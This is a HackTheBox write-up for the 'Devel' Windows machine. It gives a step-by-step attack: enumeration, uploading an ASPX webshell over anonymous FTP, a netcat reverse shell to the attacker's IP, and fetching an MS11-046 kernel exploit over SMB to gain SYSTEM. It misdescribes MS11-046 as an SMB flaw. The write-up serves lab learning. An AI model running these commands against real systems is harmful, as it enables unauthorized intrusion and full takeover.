---
description: >-
  Devel HackTheBox Easy Windows machine writeup covering aspnet_client, iisstart.htm,
  welcome.png, with practical enumeration, exploitation, foothold, and privilege escalation
  notes.
icon: windows
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - devel
  - aspnet-client
  - iisstart-htm
  - welcome-png
  - penetration-testing
  - privilege-escalation
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
---

# Devel HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Devel" %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2505).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2506).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 10.10.10.5 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2507).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Using the extractPorts function to in a concise format display open ports and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/image (2508).png" alt="" width="563"><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p21,80 10.10.10.5 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2509).png" alt=""><figcaption></figcaption></figure>

## **Service analysis**

### **Port 21 - FTP**

The FTP server is accessible with anonymous credentials. By exploring the FTP directory, we discover three files:

* **`aspnet_client`**
* **`iisstart.htm`**
* **`welcome.png`**

<figure><img src="../../../.gitbook/assets/image (2510).png" alt=""><figcaption></figcaption></figure>

The image **`welcome.png`** seems to be a standard banner.

<figure><img src="../../../.gitbook/assets/image (2511).png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP:

The HTTP server displays a page with the same banner as the one found on the FTP. This suggests that the website recovers its files directly from the FTP server.

<figure><img src="../../../.gitbook/assets/image (2512).png" alt=""><figcaption></figcaption></figure>

#### **Writing tests on the FTP**

By testing write permissions on the FTP server, we confirm that it is possible to add files with the command

```bash
put test.txt
```

<figure><img src="../../../.gitbook/assets/image (2515).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2514).png" alt=""><figcaption></figcaption></figure>

## **Exploitation - Reverse Shell via FTP**

### **Upload d’une Webshell ASPX**

We use a pre-existing webshell, **`cmd.aspx`**, from SecLists:

```bash
locate cmd.aspx
cp /usr/share/davtest/backdoors/aspx_cmd.aspx .
```

Then we import to the FTP server:

```bash
ftp 10.10.10.5
anonymous
put aspx_cmd.aspx
```

We access the webshell via the HTTP server and execute commands, for example:

```bash
ipconfig
```

<figure><img src="../../../.gitbook/assets/image (2516).png" alt=""><figcaption></figcaption></figure>

### **Upload the `nc.exe` binary for a reverse shell**

We download **`nc.exe`** from SecLists:

```bash
locate nc.exe 
cp /usr/share/SecLists/Web-Shells/FuzzDB/nc.exe .
```

Then we add to the FTP server:

```bash
ftp 10.10.10.5
anonymous
put nc.exe
```

From the webshell, we locate the **`nc.exe`** file on the target server:

```powershell
dir /s C:/nc.exe
```

### **Mise en place du reverse shell**

<figure><img src="../../../.gitbook/assets/image (2517).png" alt=""><figcaption></figcaption></figure>

**Listen to Port 443:**

We set up a lister with `nc` to listen on port 443:

```bash
rlwrap nc -nvlp 443
```

From the target machine, we execute the following command via the webshell:

```powershell
C:/inetpub/wwwroot/nc.exe -e cmd 10.10.14.26 443
```

<figure><img src="../../../.gitbook/assets/image (2518).png" alt=""><figcaption></figcaption></figure>

## **Privilege Escalation**

### Kernel Exploitation <a href="#kernel-exploitation" id="kernel-exploitation"></a>

#### **System Information Check**

With the **`systeminfo`** command, we identify that the machine uses **Windows 7 Enterprise**, which opens the possibility to exploit known vulnerabilities for this version.

```powershell
systeminfo
```

The result tells us that the machine uses **Windows 7 Enterprise**, with the following version:

```plaintext
OS VERSION: 6.1.7600 N/A Build 7600
```

<figure><img src="../../../.gitbook/assets/image (2523).png" alt=""><figcaption></figcaption></figure>

### **Exploitation Vulnerability** MS11-046 <a href="#exploitation-vulnerabilite-ms16-032" id="exploitation-vulnerabilite-ms16-032"></a>

This allows us to know that the machine may be vulnerable to some known faults, such as **MS11-046**, a vulnerability in the service **Windows SMB**.

{% embed url="https://github.com/SecWiki/windows-kernel-exploits/tree/master/MS11-046" %}

> Vulnerability **MS11-046** allows an attacker to run remotely with privileges **NT AUTHORITY/SYSTEM** via the SMB service. To exploit this vulnerability, we will transfer and run a malicious file to the target machine.

<figure><img src="../../../.gitbook/assets/image (2525).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2524).png" alt=""><figcaption></figcaption></figure>

### File Transfer Windows (smb) <a href="#file-transfer-windows" id="file-transfer-windows"></a>

> We use **smbserver.py** to share a directory containing the exploit file **ms11-046.exe**. This file is then copied to the target machine.

```bash
smbserver.py share $(pwd) -smb2support
```

From the target machine, we copied the malicious file using the SMB command:

```powershell
copy //10.10.14.26/share/ms11-046.exe ms11.exe
```

<figure><img src="../../../.gitbook/assets/image (2528).png" alt=""><figcaption></figcaption></figure>

**Performance of the operation**

Once the file is transferred, we run **ms11-046.exe** on the target machine to exploit the vulnerability and get a shell with SYSTEM privileges. To do this, we use the following command:

```powershell
./ms11.exe
```

<figure><img src="../../../.gitbook/assets/image (2529).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2531).png" alt="" width="563"><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (2530).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2532).png" alt="" width="563"><figcaption></figcaption></figure>
